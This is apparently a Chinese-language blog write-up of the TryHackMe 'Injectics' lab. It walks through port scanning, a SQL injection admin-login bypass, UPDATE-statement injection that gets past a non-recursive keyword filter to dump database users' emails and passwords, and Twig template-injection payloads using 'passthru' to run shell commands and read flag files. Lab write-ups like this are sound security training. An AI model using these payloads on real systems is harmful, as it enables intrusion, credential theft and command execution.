---
date: 2026-03-12T18:35:25+08:00
title : 'TryHackMe-Injectics'
categories:
  - Target Machine
tags:
  - tryhackme
---

```text
$ nmap 10.48.137.130 -p-

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http


http://10.10.126.152/
```

![截图 1](assets/001.png)

访问 http://10.48.137.130/login.php ，可以看到下面有一个 Login as Admin

![截图 2](assets/002.png)

点进去可以进入到 http://10.48.137.130/adminLogin007.php

![截图 3](assets/003.png)

使用 1' OR 1=1;-- -失败

![截图 4](assets/004.png)

使用 1' || 1=1;-- -成功

![截图 5](assets/005.png)

成功登录

![截图 6](assets/006.png)

这意味着如果我们的输入被用于更新数据库，查询语句很可能类似于：

```text
UPDATE <table_name> SET gold=1,silver=21,bronze=12345 WHERE `rank`=1;

在 rank 周围使用 ` 的原因是为了避免与 MySQL 中的 rank() 函数发生冲突。我们使用 ` 来表明这是一个列名。

尝试 rank=2&country=&gold=1&silver=55 where `rank`= 3;-- -&bronze=12345
```

因为 sql 语句后面的优先级高，所以应该是修改的rank为3的国家

![截图 7](assets/007.png)

因为我们使用修改数字无法成功，可能有一些未知的过滤器在工作，我们尝试在sql语句构造上修改，尝试修改 country字段

使用下面发包之后

```text
rank=1&country=USA&gold=1,country="(SELECT group_concat(schema_name) from information_schema.schemata)"&silver=55&bronze=12345
```

修改成功，但是很明显有一些过滤器过滤了一些关键语法

![截图 8](assets/008.png)

```text
rank=1&country=USA&gold=1,country="SELECT OR AND group_concat FROM WHERE '"&silver=55&bronze=12345
```

![截图 9](assets/009.png)

过滤了 select or and

尝试

```text
rank=1&country=USA&gold=1,country="SESELECTLECT"&silver=55&bronze=12345
```

确认

![截图 10](assets/010.png)

国家名称最终变为 SELECT 。因此，替换不是递归的；我们可以利用这一点来绕过过滤器。

```text
SESELECTLECT -> SE[SELECT]LECT -> SELECT
```

构造一下

```text
gold=1,country=(seSELECTlect group_concat(schema_name) from infoORrmation_schema.schemata)
```

![截图 11](assets/011.png)

成功获得所有库名，而且其实可以看到这个数据库用户权限应该很高，可以看到很多库的名

```text
rank=1&country=USA&gold=1,country=(seSELECTlect group_concat(table_name) from infoORrmation_schema.tables WHERE table_schema='bac_test')&silver=55&bronze=12345
```

![截图 12](assets/012.png)

成功2

```text
rank=1&country=USA&gold=1,country=(seSELECTlect group_concat(column_name) from infoORrmation_schema.columns WHERE table_name='users' AandND table_schema='bac_test' )&silver=55&bronze=12345
```

![截图 13](assets/013.png)

```text
rank=1&country=USA&gold=1,country=(seSELECTlect group_concat(email,':',passwoORrd) from bac_test.users)&silver=55&bronze=12345
```

![截图 14](assets/014.png)

```text
dev@injectics.thm:2342sdsfwf2wr2rf
superadmin@injectics.thm:34234vsdfwr2r2wf2r2
```

![截图 15](assets/015.png)

```text
THM{INJECTICS_ADMIN_PANEL_007}
```

![截图 16](assets/016.png)

在这里可以更新个人信息

![截图 17](assets/017.png)

这里会更新，那么考虑 SSTI

![截图 18](assets/018.png)

![截图 19](assets/019.png)

修改 First Name

![截图 20](assets/020.png)

![截图 21](assets/021.png)

由于应用程序使用了 PHP ，很可能它采用了 Twig 模板引擎。我们可以通过以下载荷来确认这一点：

```text
{{['id']|filter('system')}}
```

寻找其他已知的有效载荷以在 Twig 中执行代码。

![截图 22](assets/022.png)

实际上可能是 Blade、Mustache、Twig

![截图 23](assets/023.png)

不是 Blade

![截图 24](assets/024.png)

就是  Twig

![截图 25](assets/025.png)

![截图 26](assets/026.png)

这个可以正常使用，但是没有执行命令，可能是被禁用了

我们尝试更换函数

PayloadAllThings 里面的payload可以，但是主机不一定有join过滤器

```text
{{['id',""]|sort('passthru')}}

{{['ls',""]|sort('passthru')}}
```

![截图 27](assets/027.png)

```text
{{['cat flags/5d8af1dc14503c7e4bdc8e51a3469f48.txt',""]|sort('passthru')}}
```

![截图 28](assets/028.png)
